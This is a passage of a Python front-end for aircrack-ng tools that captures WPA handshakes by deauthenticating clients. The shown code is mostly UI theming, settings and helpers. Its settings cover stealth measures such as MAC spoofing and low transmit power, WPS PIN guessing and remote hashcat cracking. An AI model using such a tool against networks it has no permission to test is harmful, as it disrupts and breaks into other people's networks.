#!/usr/bin/env python3
"""
packet.py — WPA handshake capture helper (airodump-ng / aireplay-ng front-end).

Authorized use only: run this against networks and devices you own or are
explicitly permitted to test. Deauthentication frames disrupt live clients.

Workflow:
  1. pick a wireless interface and put it in monitor mode
  2. live-scan for nearby access points
  3. pick a target AP; the tool finds associated clients
  4. capture on the AP's channel while sending targeted deauths
  5. stop automatically the moment a WPA handshake is captured
  6. restore the card to managed mode on exit (always)
"""

import contextlib
import fnmatch
import functools
import getpass
import glob
import hashlib
import html as _htmlmod
import io
import itertools
import json
import math
import os
import random
import re
import threading
import shutil
import signal
import subprocess
import sys
import time
from datetime import datetime

# Precompiled once (used on every nav redraw — never recompile per frame).
_ANSI_RE = re.compile(r"\x1b\[[0-9;]*m")

# ─── terminal styling ────────────────────────────────────────────────────────
_TTY = sys.stdout.isatty()


def _c(code):
    return code if _TTY else ""


BOLD = _c("\033[1m")
DIM = _c("\033[2m")
BLINK = _c("\033[5m")
RED = _c("\033[31m")
GREEN = _c("\033[32m")
YELLOW = _c("\033[33m")
BLUE = _c("\033[34m")
CYAN = _c("\033[36m")
RESET = _c("\033[0m")


def _rgb(r, g, b):
    return _c(f"\033[38;2;{r};{g};{b}m")


# ─── neon / cyberpunk palette (truecolor, theme-swappable) ───────────────────
# Each theme: (pink/accent1, cyan/accent2, purple/frame, green/ok,
#              blue, yellow, grid, ghost)
THEMES = {
    # ── SIGNATURE · LANCUT house palette — vivid neon tuned for readability ──
    "lancut":     ((255, 92, 170), (84, 232, 228), (170, 132, 255),
                   (96, 230, 150), (108, 172, 255), (248, 202, 120),
                   (34, 40, 62), (134, 148, 178)),
    # ── PRO · muted/modern — calm, high-readability palettes for long sessions ──
    "slate":      ((124, 162, 214), (116, 196, 198), (92, 108, 138),
                   (138, 196, 150), (120, 156, 212), (212, 188, 132),
                   (36, 44, 60), (138, 150, 172)),
    "nord":       ((180, 142, 173), (136, 192, 208), (94, 129, 172),
                   (163, 190, 140), (129, 161, 193), (235, 203, 139),
                   (59, 66, 82), (134, 146, 168)),
    "carbon":     ((88, 166, 255), (201, 209, 217), (110, 118, 129),
                   (86, 211, 146), (88, 166, 255), (210, 180, 120),
                   (33, 38, 45), (139, 148, 158)),
    "catppuccin": ((245, 194, 231), (148, 226, 213), (203, 166, 247),
                   (166, 227, 161), (137, 180, 250), (249, 226, 175),
                   (49, 50, 68), (166, 173, 200)),
    "gruvbox":    ((254, 128, 25), (142, 192, 124), (211, 134, 155),
                   (184, 187, 38), (131, 165, 152), (250, 189, 47),
                   (60, 56, 54), (168, 153, 132)),
    "midnight":   ((124, 142, 255), (96, 224, 255), (86, 72, 210),
                   (104, 255, 205), (124, 164, 255), (186, 206, 255),
                   (22, 30, 72), (116, 126, 170)),
    "mono":       ((235, 235, 235), (200, 200, 200), (160, 160, 160),
                   (220, 220, 220), (180, 180, 180), (240, 240, 240),
                   (70, 70, 70), (130, 130, 130)),
    # ── NEON · synthwave / cyberpunk — bold, high-energy ──
    "synthwave":  ((255, 46, 136), (0, 255, 231), (176, 82, 255),
                   (57, 255, 136), (64, 160, 255), (255, 221, 51),
                   (90, 40, 120), (120, 120, 140)),
    "outrun":     ((255, 46, 150), (46, 226, 255), (140, 72, 240),
                   (72, 240, 158), (92, 128, 255), (255, 190, 92),
                   (56, 26, 84), (140, 120, 174)),
    "cyberpunk":  ((255, 45, 205), (0, 240, 255), (240, 222, 40),
                   (64, 255, 150), (90, 160, 255), (253, 236, 60),
                   (72, 60, 18), (150, 142, 110)),
    "inferno":    ((255, 80, 60), (255, 160, 40), (205, 45, 30),
                   (120, 230, 140), (255, 120, 40), (255, 210, 60),
                   (40, 20, 12), (184, 134, 112)),
    # ── RETRO · themed ──
    "aurora":     ((255, 122, 192), (86, 240, 214), (158, 126, 255),
                   (96, 240, 160), (108, 170, 255), (248, 208, 118),
                   (40, 54, 78), (138, 156, 178)),
    "tokyo":      ((247, 118, 142), (125, 207, 255), (187, 154, 247),
                   (158, 230, 140), (122, 162, 247), (224, 175, 104),
                   (40, 46, 66), (122, 130, 160)),
    "dracula":    ((255, 121, 198), (139, 233, 253), (189, 147, 249),
                   (80, 250, 123), (108, 142, 232), (241, 250, 140),
                   (64, 68, 92), (128, 132, 168)),
    "matrix":     ((0, 255, 90), (120, 255, 120), (0, 180, 70),
                   (57, 255, 136), (0, 200, 120), (180, 255, 120),
                   (20, 80, 30), (90, 130, 90)),
    "mrrobot":    ((200, 16, 28), (46, 236, 92), (40, 140, 64),
                   (80, 248, 116), (56, 150, 120), (210, 168, 58),
                   (20, 70, 36), (104, 156, 112)),
}

# Curated groups for the theme picker — Recommended first, then labeled
# categories, so the set is easy to scan. Every theme appears exactly once.
THEME_RECOMMENDED = ["lancut", "slate", "aurora", "nord", "catppuccin", "tokyo"]
THEME_GROUPS = [
    ("PRO · muted/modern", ["carbon", "gruvbox", "midnight", "mono"]),
    ("NEON · synthwave", ["synthwave", "outrun", "cyberpunk"]),
    ("RETRO · themed", ["dracula", "matrix", "mrrobot"]),
]


NEON_PINK = NEON_CYAN = NEON_PURPLE = NEON_GREEN = ""
NEON_BLUE = NEON_YELLOW = GRID = GHOST = ""


CURRENT_THEME = "lancut"


def set_theme(name):
    """Apply a color theme by name, updating the module-level palette."""
    global CURRENT_THEME
    if name not in THEMES:
        name = "synthwave"
    CURRENT_THEME = name
    pk, cy, pu, gr, bl, ye, gd, gh = THEMES[name]
    g = globals()
    g["NEON_PINK"] = _rgb(*pk)
    g["NEON_CYAN"] = _rgb(*cy)
    g["NEON_PURPLE"] = _rgb(*pu)
    g["NEON_GREEN"] = _rgb(*gr)
    g["NEON_BLUE"] = _rgb(*bl)
    g["NEON_YELLOW"] = _rgb(*ye)
    g["GRID"] = _rgb(*gd)
    g["GHOST"] = _rgb(*gh)
    g["_FRAME"] = g["NEON_PURPLE"]


set_theme("slate")


# Customizable defaults (reset target). Operational keys only — never touches
# iface / workdir / scan results / detected tools.
DEFAULT_SETTINGS = {
    "theme": "lancut",        # LANCUT signature palette
    "layout": "aurora",          # panel structure (see LAYOUTS) — separate axis
    "band": "abg",               # all bands (2.4 + 5 GHz) — passive, no TX cost
    "animate": True,
    "scan_secs": 30,             # stealth profile: patient passive listen
    "dwell": 7,                  # longer dwell to catch beacons without probing
    "active": False,             # OPSEC: passive only — zero probe TX
    "cap_timeout": 60,           # enough for a deauth-assisted handshake
    "deauth_burst": 2,           # OPSEC: minimal deauth TX footprint
    "scope": [],
    "range_boost": False,        # OPSEC: no TX boost — stay quiet
    "low_rate": False,           # lock slow legacy rates for max reach (Extreme)
    "reg_domain": "",
    "scan_passes": 2,            # stealth profile
    "random_mac": True,          # OPSEC: randomize MAC by default
    "mac_vendor": True,          # spoof to a REAL vendor OUI (blend in) vs 02:..
    "mac_rotate": "scan",        # OPSEC: fresh MAC before every scan
    "jitter": True,              # random timing jitter on TX actions (less scriptable)
    "tx_stealth": True,          # OPSEC: clamp TX power LOW (quiet, short-range)
    "wps_pin_delay": 5,          # seconds between WPS PIN tries (0 = fastest)
    "hc_brain": False,           # hashcat brain: skip already-tried candidates
    "remote_host": "",           # user@host of a beefier GPU box for offload crack
    "auto_crack": False,         # crack a fresh capture immediately, no prompt
    "auto_resume": False,        # resume an interrupted hashcat session at launch
    "auto_range": False,         # auto-pick the range profile from what's seen
    "range_profile": "stealth",  # one-knob distance preset (see RANGE_PROFILES)
    # ── layout knobs (shape axis — see LAYOUTS / _panel_model) ──
    "layout_width": 90,          # wide enough to fit full function descriptions
    "density": "comfortable",    # show every action's one-line description
    "show_targets": True,        # draw the live TOP-TARGETS block where it fits
    "show_opsec": True,          # show the OPSEC row (FORCED on when MAC exposed)
    # ── navigation (interaction model — see _nav_panel) ──
    "nav": "hybrid",             # "hybrid" (arrows+mouse+keys) | "classic" (typed)
    "nav_mouse": True,           # click a row to run it (hybrid mode)
    "nav_arrows": True,          # arrow keys / wheel move the highlight (hybrid)
    "collapsed": [],             # menu sections folded away (toggle with /r /a /c…)
}


# ─── Range / reach, as ONE easy knob ─────────────────────────────────────────
# "How far are you reaching?" Each profile sets every real distance lever at
# once — TX power boost, how many passes we sweep, how long we dwell/listen, and
# whether we actively probe — so the operator picks ONE thing instead of tuning
# six. The individual knobs below the picker still override, which flips the
# shown profile to "custom". Nothing here fakes reach: TX power is still clamped
# by the driver's legal ceiling and RX is card-limited — these just stop leaving
# free range on the table (missed channels, too-short listens, no active pull).
RANGE_PROFILES = {
    "optimal":  {"label": "Optimal — full range + fast sweeps, OPSEC identity (recommended)",
                 "range_boost": True,  "active": True,  "scan_passes": 2,
                 "scan_secs": 25, "dwell": 5, "deauth_burst": 8, "low_rate": False},
    "close":    {"label": "Close — same room, fastest",
                 "range_boost": False, "active": False, "scan_passes": 1,
                 "scan_secs": 12, "dwell": 3, "deauth_burst": 3, "low_rate": False},
    "balanced": {"label": "Balanced — normal home/office (default)",
                 "range_boost": False, "active": False, "scan_passes": 1,
                 "scan_secs": 20, "dwell": 5, "deauth_burst": 4, "low_rate": False},
    "far":      {"label": "Far — weak/distant AP, more power & patience",
                 "range_boost": True,  "active": True,  "scan_passes": 3,
                 "scan_secs": 35, "dwell": 8, "deauth_burst": 6, "low_rate": False},
    "stealth":  {"label": "Stealth — passive only, zero probe TX, max OPSEC",
                 "range_boost": False, "active": False, "scan_passes": 2,
                 "scan_secs": 30, "dwell": 7, "deauth_burst": 2, "low_rate": False},
    "wardrive": {"label": "War-drive — moving, short dwell, grab & go",
                 "range_boost": True,  "active": True,  "scan_passes": 1,
                 "scan_secs": 10, "dwell": 1, "deauth_burst": 3, "low_rate": False},
    "max":      {"label": "Max reach — everything on, slowest & loudest",
                 "range_boost": True,  "active": True,  "scan_passes": 4,
                 "scan_secs": 45, "dwell": 10, "deauth_burst": 8, "low_rate": False},
    # The absolute ceiling. Everything "max" does, PLUS the two real reach levers
    # the others leave on the table: power-save forced off (radio stays awake to
    # hear faint replies) and TX locked to slow legacy 1-11 Mbps rates, which
    # survive far more path loss than high-MCS frames — so injected deauth/probe
    # frames physically reach farther. Slower throughput is the honest trade; it
    # cannot and does not push TX past the regdomain/hardware ceiling.
    "extreme":  {"label": "EXTREME — absolute max reach: power-save off + slow long-haul rates (slowest)",
                 "range_boost": True,  "active": True,  "scan_passes": 5,
                 "scan_secs": 60, "dwell": 12, "deauth_burst": 10, "low_rate": True},
}
RANGE_ORDER = ["optimal", "stealth", "close", "balanced", "far", "wardrive",
               "max", "extreme"]
# The levers a profile drives (reg_domain stays separate — it's location-based).
_RANGE_LEVERS = ("range_boost", "active", "scan_passes", "scan_secs", "dwell",
                 "deauth_burst", "low_rate")


def apply_range_profile(state, name):
    """Write a range profile's levers into state. Returns the profile label."""
    prof = RANGE_PROFILES.get(name)
    if not prof:
        return None
    for lever in _RANGE_LEVERS:
        state[lever] = prof[lever]
    state["range_profile"] = name
    return prof["label"]


def current_range_profile(state):
    """Name of the profile matching the live levers, or 'custom' if hand-tuned."""
    for name in RANGE_ORDER:
        prof = RANGE_PROFILES[name]
        if all(state.get(lever) == prof[lever] for lever in _RANGE_LEVERS):
            return name
    return "custom"


def _auto_range_profile(state, aps):
    """Condition-aware auto-tune: pick a range profile from what's actually on air
    so the operator never has to. Sparse or weak field → reach harder (far: more
    passes + boost); dense + strong field → go fast (optimal). Only ever touches
    the same sweep/boost levers the manual picker sets. Returns the chosen profile
    name if it changed the levers, else None."""
    if not aps:
        name = "far"                               # nothing seen → reach out
    else:
        strong = sum(1 for a in aps if _ap_power(a) > -70)
        if len(aps) <= 5 or strong == 0:
            name = "far"                           # sparse/weak → patient + boost
        else:
            name = "optimal"                       # healthy field → fast
    if current_range_profile(state) == name:
        return None
    apply_range_profile(state, name)
    return name


def _config_home():
    """Real user's home even under sudo, so config isn't buried in /root."""
    user = os.environ.get("SUDO_USER")
    if user:
        return os.path.expanduser(f"~{user}")
    return os.path.expanduser("~")


# Everything LANCUT (and its sibling AEGIS) uses lives under ONE sorted home:
#   ~/AIRCRACK/LANCUT/{bin,config,data/{lancut,aegis},wordlists}
# so nothing is scattered across ~/CLAUDE, ~/.config and ~/AEGIS any more.
SUITE_DIR = os.path.join(_config_home(), "AIRCRACK", "LANCUT")
CONFIG_PATH = os.path.join(SUITE_DIR, "config", "settings.json")
WORKDIR_DEFAULT = os.path.join(SUITE_DIR, "data", "lancut")
SUITE_WORDLISTS = os.path.join(SUITE_DIR, "wordlists")
# Persisted wordlist sampling/line-count cache (keyed by path→[size,mtime,value]).
# Sampling a rockyou-class list and line-counting it is slow; persisting the
# results makes the FIRST crack of every later session instant for unchanged
# files, so a full ~/Downloads of big lists is never re-read needlessly.
WLCACHE_PATH = os.path.join(SUITE_DIR, "config", "wordlist_cache.json")
_WLCACHE_LOADED = False


def load_settings():
    """Return DEFAULT_SETTINGS overlaid with any saved values."""
    cfg = dict(DEFAULT_SETTINGS)
    try:
        with open(CONFIG_PATH, encoding="utf-8") as fh:
            saved = json.load(fh)
        if not isinstance(saved, dict):     # a truncated/garbled file could be a
            saved = {}                      # JSON array/scalar — ignore, use defaults
        for k in DEFAULT_SETTINGS:          # only known keys, typed safely
            if k in saved and type(saved[k]) is type(DEFAULT_SETTINGS[k]):
                cfg[k] = saved[k]
        # Persisted capture directory (not part of reset-able defaults).
        if isinstance(saved.get("workdir"), str) and saved["workdir"]:
            cfg["workdir"] = saved["workdir"]
    except (OSError, ValueError):
        pass
    # Band normalization (no-fake): only the four bands the picker offers are
    # unambiguous for channel/band labelling. A stale "all" (or any unknown token)
    # from an older build would drive a mixed 2.4+5+6 GHz sweep whose CSV can't
    # tell 5 GHz from 6 GHz by channel number — so a 6 GHz AP would be shown as
    # 5 GHz. Collapse any such token to the safe 2.4+5 GHz sweep; 6 GHz has its
    # own dedicated, correctly-tagged survey.
    if cfg.get("band") not in ("bg", "a", "abg", "6"):
        cfg["band"] = "abg"
    return cfg


def save_settings(state):
    """Persist the customizable keys (and capture dir) to the config file."""
    try:
        os.makedirs(os.path.dirname(CONFIG_PATH), exist_ok=True)
        data = {k: state[k] for k in DEFAULT_SETTINGS if k in state}
        if state.get("workdir"):
            data["workdir"] = state["workdir"]
        with open(CONFIG_PATH, "w", encoding="utf-8") as fh:
            json.dump(data, fh, indent=2)
        # If running under sudo, hand ownership back to the real user.
        user = os.environ.get("SUDO_USER")
        if user and shutil.which("chown"):
            run(["chown", "-R", f"{user}:{user}",
                 os.path.dirname(CONFIG_PATH)])
        return True
    except OSError:
        return False


def _scan_cache_path(state):
    return os.path.join(state.get("workdir", "."), ".lancut_session.json")


def _save_scan(state):
    """Persist the last scan map (APs + clients) so a restart doesn't start blind.
    Best-effort — a write failure is silent and never blocks a scan."""
    try:
        with open(_scan_cache_path(state), "w", encoding="utf-8") as fh:
            json.dump({"ts": time.time(), "band": state.get("band"),
                       "aps": state.get("aps", []),
                       "stations": state.get("stations", [])}, fh)
    except (OSError, TypeError):
        pass


def _load_scan(state):
    """Offer to reload the last saved scan map at startup (so you keep your targets
    and scope across restarts). Opt-in — it only loads on a 'yes'."""
    try:
        with open(_scan_cache_path(state), encoding="utf-8") as fh:
            data = json.load(fh)
    except (OSError, ValueError):
        return
    aps = data.get("aps") or []
    if not aps:
        return
    age = _fmt_eta(max(0, time.time() - float(data.get("ts", 0) or 0)))
    if ask(f"found a saved map of {len(aps)} AP(s) from {age} ago — reload it? "
           f"[Y/n]", default="y").lower().startswith("y"):
        state["aps"] = aps
        state["stations"] = data.get("stations") or []
        ok(f"reloaded {len(aps)} AP(s), {len(state['stations'])} client(s) "
           f"{GHOST}(re-scan to refresh signal/clients){RESET}")
        # Surface the rest of the engagement state that's already on disk so you
        # see exactly where you left off — scope is kept in settings, captures and
        # recovered keys live in the workdir.
        try:
            ncap = len(list_captures(state.get("workdir", ".")))
        except Exception:  # noqa: BLE001
            ncap = 0
        nscope = len(state.get("scope") or [])
        bits = []
        if nscope:
            bits.append(f"{nscope} scope target(s) kept")
        if ncap:
            bits.append(f"{ncap} capture(s) on disk")
        if bits:
            info(" · ".join(bits) + " — picking up where you left off")


def info(msg):
    print(f"{CYAN}::{RESET} {msg}")


def ok(msg):
    print(f"{GREEN}✓{RESET} {msg}")


def warn(msg):
    print(f"{YELLOW}!{RESET} {msg}")


def err(msg):
    print(f"{RED}✗{RESET} {msg}", file=sys.stderr)


def die(msg, code=1):
    err(msg)
    sys.exit(code)


def notify(title, message, sound=True):
    """Best-effort desktop + audible alert for a long-running result (handshake
    captured, key cracked) so you can walk away from a capture/crack and still be
    told the moment it lands. A convenience ping only — it never claims an
    operation happened and silently does nothing if the bits aren't present. Under
    sudo it targets the REAL user's X/DBus session so the toast actually appears."""
    try:                                       # terminal bell — always safe
        sys.stdout.write("\a")
        sys.stdout.flush()
    except OSError:
        pass
    user = os.environ.get("SUDO_USER")
    uid = None
    if user:
        try:
            uid = int(capture(["id", "-u", user]).strip() or "0") or None
        except (ValueError, OSError):
            uid = None

    def _spawn(argv):
        if user:                               # re-enter the real user's session
            envargs = ["env", "DISPLAY=:0"]
            if uid:
                envargs.append("DBUS_SESSION_BUS_ADDRESS="
                               f"unix:path=/run/user/{uid}/bus")
            argv = ["sudo", "-u", user] + envargs + argv
        try:
            subprocess.Popen(argv, stdout=subprocess.DEVNULL,
                             stderr=subprocess.DEVNULL)
        except OSError:
            pass

    if shutil.which("notify-send"):
        _spawn(["notify-send", "-a", "LANCUT", str(title), str(message)])
    if sound and shutil.which("paplay"):
        for p in ("/usr/share/sounds/freedesktop/stereo/complete.oga",
                  "/usr/share/sounds/freedesktop/stereo/bell.oga"):
            if os.path.exists(p):
                _spawn(["paplay", p])
                break


_VERSION = "v.5 · click-fix"
_LOGO = r"""   _    ___,  , _     ___  _        ______
\_|_)  /   | /|/ \   / (_)(_|    | (_) |
  |   |    |  |   | |       |    |     |
 _|   |    |  |   | |       |    |   _ |
(/\___/\__/\_/|   |_/\___/   \__/\_/(_/"""


@functools.lru_cache(maxsize=1024)
def _gradient_line(text, c1, c2):
    """Fade each character from c1 (r,g,b) to c2 across the string.

    Cached: for a given (text, c1, c2) the per-character 24-bit sequence is
    identical, so the panel's decorative rules/wordmark no longer rebuild the
    whole gradient string on every redraw (every keypress in nav mode)."""
    if not _TTY:
        return text
    n = max(1, len(text) - 1)
    out = []
    for i, ch in enumerate(text):
        r = int(c1[0] + (c2[0] - c1[0]) * i / n)
        g = int(c1[1] + (c2[1] - c1[1]) * i / n)
        b = int(c1[2] + (c2[2] - c1[2]) * i / n)
        out.append(f"\033[38;2;{r};{g};{b}m{ch}")
    return "".join(out) + RESET


def _pause(secs):
    if _TTY:
        time.sleep(secs)


def _type(text, delay=0.028, color=""):
    """Typewriter print, respecting the no-TTY (piped) case."""
    end = RESET if color else ""
    for ch in text:
        sys.stdout.write(f"{color}{ch}{end}")
        sys.stdout.flush()
        if _TTY:
            time.sleep(delay)
    print()


def _glitch_reveal(text, color="", frames=4, settle=0.045):
    """Print text as corruption that resolves into clean characters."""
    if not _TTY:
        print(f"  {color}{text}{RESET}")
        return
    for i in range(frames):
        amt = 0.6 * (1 - i / frames)
        sys.stdout.write(f"\r  {color}{_glitch(text, amt)}{RESET}")
        sys.stdout.flush()
        time.sleep(settle)
    sys.stdout.write(f"\r  {color}{text}{RESET}\n")
    sys.stdout.flush()


# A skull, drawn with a red→green gradient in the fsociety boot sequence.
# (No double-quotes in the art — a run of three would close this string.)
_FS_MASK = r'''
            uuuuuuu
         uu$$$$$$$$$uu
      uu$$$$$$$$$$$$$$$uu
     u$$$$$$$$$$$$$$$$$$$u
     u$$$$$"  "$$$"  "$$$$$u
     "$$$$"    u$u    "$$$$"
      $$$u     u$u     u$$$
      $$$u    u$$$u    u$$$
       "$$$uu$$   $$uu$$$"
        "$$$$$$" "$$$$$$"
          u$$$$$u$$$$$u
           u$"$"$"$"$u
 uuu       $u$ $ $ $u$       uuu
u$$$$       $$$$u$u$$$      u$$$$
 $$$$$uu     "$$$$$$$"   uu$$$$$$
  ""$$$$$uuu  """""  uuu$$$$$$""
 $$$"""$$$$$$$$uuuu$$$$$$$$"""$$$
  """    ""$$$$$$$$$$$$""    """
     uu$$$$$$$$$$$$$$$$$uu
    $$$$$$""""     """"$$$$$$
      "$$$"           "$$$"
'''

_FSOCIETY = r"""
   __                _      _
  / _|___  ___  ___ (_) ___| |_ _   _
 | |_/ __|/ _ \/ __|| |/ _ \ __| | | |
 |  _\__ \ (_) \__ \| |  __/ |_| |_| |
 |_| |___/\___/|___/|_|\___|\__|\__, |
                                |___/
"""


def mrrobot_intro():
    """fsociety-styled splash for the Mr. Robot theme — pure visual art, no
    fake status lines. Nothing here claims to perform an operation."""
    _clear_screen()
    red = f"{BOLD}{NEON_PINK}"
    amb, gh = NEON_YELLOW, GHOST

    # glitchy static (decorative only).
    if _TTY:
        print(f"  {_glitch_bar(54)}")
    _pause(0.15)

    _type("Hello, friend.", 0.065, red)
    _pause(0.5)

    # fsociety quotes — clearly show flavor, not tool output.
    for line in [
        "our democracy has been hacked.",
        "control — it's an illusion.",
        "we are fsociety.",
        "we are finally awake.",
    ]:
        _glitch_reveal(line, gh)
        _pause(0.1)
    _pause(0.25)

    # the skull, bleeding red → dried-blood.
    for row in _FS_MASK.split("\n"):
        if row.strip("\n"):
            print("  " + _gradient_line(row, THEMES["mrrobot"][0],
                                        THEMES["mrrobot"][2]))
            _pause(0.035)
    # wordmark, dried-blood → phosphor green.
    for row in _FSOCIETY.split("\n"):
        if row.strip("\n"):
            print("  " + _gradient_line(row, THEMES["mrrobot"][2],
                                        THEMES["mrrobot"][1]))
    print()
    _type("OPSEC-first · stay quiet · stay unseen", 0.012, amb)
    _pause(0.45)


def _draw_logo(wipe=False):
    """Draw the flowing LANCUT wordmark with a VERTICAL cyan→purple fade (top
    rows cyan, bottom rows purple — like the reference art) plus a version tag,
    then the tagline. When wipe (and TTY), reveal it row by row."""
    pk, cy, pu = THEMES[CURRENT_THEME][0], THEMES[CURRENT_THEME][1], \
        THEMES[CURRENT_THEME][2]
    rows = [r for r in _LOGO.split("\n") if r.strip()]
    n = max(1, len(rows) - 1)

    def _lerp(a, b, t):
        return tuple(int(a[k] + (b[k] - a[k]) * t) for k in range(3))

    for i, row in enumerate(rows):
        t = i / n                       # 0 at top → 1 at bottom
        start = _lerp(cy, pu, t)        # vertical fade, with a gentle
        end = _lerp(cy, pu, min(1.0, t + 0.22))   # horizontal shimmer
        line = "  " + _gradient_line(row, start, end)
        if i == 0:                      # version tag, top-right (like the art)
            line += " " * max(2, 56 - len(row)) + f"{GHOST}{_VERSION}{RESET}"
        print(line)
        if wipe and _TTY:
            _pause(0.05)
    if CURRENT_THEME == "mrrobot":
        tagline = "⟦ fsociety // LANCUT ⟧   hello, friend."
    else:
        tagline = "⟦ LANCUT · WPA PANEL ⟧   OPSEC-first · stay unseen"
    print("  " + _gradient_line(tagline, cy, pk))
    print(f"  {GRID}{'▁' * 56}{RESET}\n")


def banner(animate=True):
    _clear_screen()
    play = animate and _TTY
    if play and CURRENT_THEME == "mrrobot":
        mrrobot_intro()
    elif play and CURRENT_THEME in THEME_INTROS:
        THEME_INTROS[CURRENT_THEME]()
    _draw_logo(wipe=play and CURRENT_THEME in ANIMATED_THEMES)


# ─── animated theme intros (pure visual art — NEVER claim a tool operation) ───
# These play once at boot (and as a preview when you switch to the theme). They
# are decorative only: colour, sparkle and sweep. No status line here reports a
# real operation, so the no-fake rule is never in play. All are TTY-guarded —
# piped/non-TTY runs collapse to a single clean final frame.
def _anim_block(frames, delay=0.08):
    """Play a list of equal-height text blocks in place (cursor-up redraw).
    Non-TTY: just print the final frame. Decorative only."""
    if not frames:
        return
    h = len(frames[0])
    if not _TTY:
        for ln in frames[-1]:
            print(ln)
        return
    for ln in frames[0]:
        print(ln)
    for fr in frames[1:]:
        time.sleep(delay)
        sys.stdout.write(f"\033[{h}A")
        for ln in fr:
            sys.stdout.write("\r\033[K" + ln + "\n")
    sys.stdout.flush()


def _intro_aurora():
    """An aurora-borealis curtain — diagonal waves of teal/violet/rose light
    shimmer across the sky, with the odd star, before the logo. Decorative only
    (no fake tool output); honours the animate setting + TTY via _anim_block."""
    _clear_screen()
    p = THEMES["aurora"]
    rose, teal, violet = _rgb(*p[0]), _rgb(*p[1]), _rgb(*p[2])
    white = _c("\033[38;2;235;245;255m")
    hues = [violet, teal, rose, teal, violet, _rgb(*p[4])]   # +cool blue accent
    shades = "░▒▓█▓▒░"                 # len 7: soft → bright → soft ribbon
    W, H = 46, 5
    frames = []
    for f in range(16):
        block = []
        for i in range(H):
            row = "  "
            for j in range(W):
                w = (j + i * 2 - f * 2) % 12      # integer triangle wave 0..6
                tri = w if w <= 6 else 12 - w
                g = shades[tri]
                c = hues[(j + f) % len(hues)]
                if g == "█" and random.random() < 0.07:
                    c = white                      # starlight on the brightest cell
                row += f"{c}{g}{RESET}"
            block.append(row)
        frames.append(block)
    _anim_block(frames, 0.075)
    print("  " + _gradient_line("✦   a u r o r a   ✦", p[2], p[1]))
    _pause(0.22)


# Registry: which themes have a signature intro + an animated logo entrance.
THEME_INTROS = {
    "aurora": _intro_aurora,
}
ANIMATED_THEMES = set(THEME_INTROS)


# ─── shell helpers ───────────────────────────────────────────────────────────
def run(cmd, check=False, quiet=True, timeout=120):
    """Run a command (list form). Returns CompletedProcess. A command that wedges
    is killed after `timeout`s (None = wait forever) so a stuck tool can never
    freeze the panel; on timeout a returncode-124 result is returned instead of
    hanging. `check=True` still raises CalledProcessError on a non-zero exit."""
    # stdin=DEVNULL so a tool that prompts (e.g. aircrack-ng on a malformed cap)
    # gets EOF and exits at once instead of blocking on the terminal up to the
    # full timeout — no interactive child can ever wedge the panel.
    kw = {"stdin": subprocess.DEVNULL}
    if quiet:
        kw.update(stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    else:
        kw.update(capture_output=True, text=True)
    try:
        return subprocess.run(cmd, check=check, timeout=timeout, **kw)
    except subprocess.TimeoutExpired:
        return subprocess.CompletedProcess(cmd, 124, "", "")
    except (TypeError, ValueError):     # a None/bad arg in cmd (e.g. no iface yet)
        return subprocess.CompletedProcess(cmd, 125, "", "")


def capture(cmd, timeout=120):
    """Run a command and return stdout as text. Returns "" if the tool is missing,
    wedges past `timeout`s, or the command list has a bad/None arg (e.g. an
    interface that isn't selected yet in offline mode) — it degrades to 'no
    output' instead of crashing or freezing the panel."""
    try:
        # stdin=DEVNULL: a child that prompts gets EOF and exits immediately
        # instead of blocking on the terminal for the whole timeout.
        return subprocess.run(cmd, capture_output=True, text=True,
                              timeout=timeout,
                              stdin=subprocess.DEVNULL).stdout
    except (subprocess.TimeoutExpired, OSError, TypeError, ValueError):
        return ""


def clipboard_copy(text):
    """Copy `text` to the system clipboard with whatever tool is present
    (wl-copy on Wayland, else xclip/xsel on X11). Returns the tool name on
    success, "" otherwise — best-effort, never raises, so a recovered password
    is one keypress away when a clipboard tool exists."""
    for tool, cmd in (("wl-copy", ["wl-copy"]),
                      ("xclip", ["xclip", "-selection", "clipboard"]),
                      ("xsel", ["xsel", "-b", "-i"])):
        if shutil.which(tool):
            try:
                p = subprocess.run(cmd, input=text, text=True, timeout=5,
                                   stdout=subprocess.DEVNULL,
                                   stderr=subprocess.DEVNULL)
                if p.returncode == 0:
                    return tool
            except (OSError, subprocess.TimeoutExpired):
                continue
    return ""


def _mouse_off():
    """Disable every terminal mouse-reporting mode. Belt-and-suspenders so a stray
    click can NEVER echo a raw sequence (e.g. ^[[<0;6;12M) into a text prompt — even
    if a previous run left mouse mode on."""
    if _TTY:
        try:
            sys.stdout.write("\033[?1000l\033[?1002l\033[?1003l\033[?1006l")
            sys.stdout.flush()
        except OSError:
            pass


def ask(prompt, default=None):
    _mouse_off()                 # no prompt ever receives mouse-click bytes
    suffix = f" [{default}]" if default is not None else ""
    try:
        val = input(f"{BOLD}?{RESET} {prompt}{suffix}: ").strip()
    except EOFError:
        val = ""
    return val or (default if default is not None else "")


def ask_int(prompt, lo, hi, default=None):
    while True:
        raw = ask(prompt, default=str(default) if default is not None else None)
        try:
            n = int(raw)
            if lo <= n <= hi:
                return n
        except ValueError:
            pass
        warn(f"enter a number between {lo} and {hi}")


def quickgo(plan):
    """One-Enter launcher: show the plan this action will run with the CURRENT
    settings, and let the user fire it with a single Enter — or type 'e' to edit
    every value by hand. Returns True to run as-is, False to prompt in detail.
    Nothing is hidden: the exact plan is printed before you commit."""
    print(f"  {NEON_GREEN}▶ plan:{RESET} {plan}")
    ans = ask(f"{GHOST}[Enter] go · [e] edit the details{RESET}",
              default="").strip().lower()
    return not ans.startswith("e")


# ─── preconditions ───────────────────────────────────────────────────────────
REQUIRED = ["iw", "ip", "airodump-ng", "aireplay-ng", "aircrack-ng"]


def preflight():
    if os.geteuid() != 0:
        die("must be run as root (try: sudo python packet.py)")
    missing = [t for t in REQUIRED if shutil.which(t) is None]
    if missing:
        die("missing tools: " + ", ".join(missing) +
            "\n  install the aircrack-ng suite and iproute2/iw")
    ok("root privileges and required tools present")


def wireless_interfaces():
    out = capture(["iw", "dev"])
    return [line.split()[1] for line in out.splitlines()
            if line.strip().startswith("Interface")]


def iface_phy(iface):
    """Return the wiphy name (e.g. 'phy0') backing an interface, or None when
    there's no interface (offline mode) or it can't be determined."""
    if not iface:
        return None
    for line in capture(["iw", "dev", iface, "info"]).splitlines():
        line = line.strip()
        if line.startswith("wiphy"):
            return "phy" + line.split()[1]
    return None


def interface_table():
    """Return list of (phy, iface, type) from `iw dev`."""
    phy = name = None
    rows = []
    for line in capture(["iw", "dev"]).splitlines():
        s = line.strip()
        if s.startswith("phy#"):
            phy = "phy" + s[4:]
        elif s.startswith("Interface "):
            name = s.split()[1]
        elif s.startswith("type "):
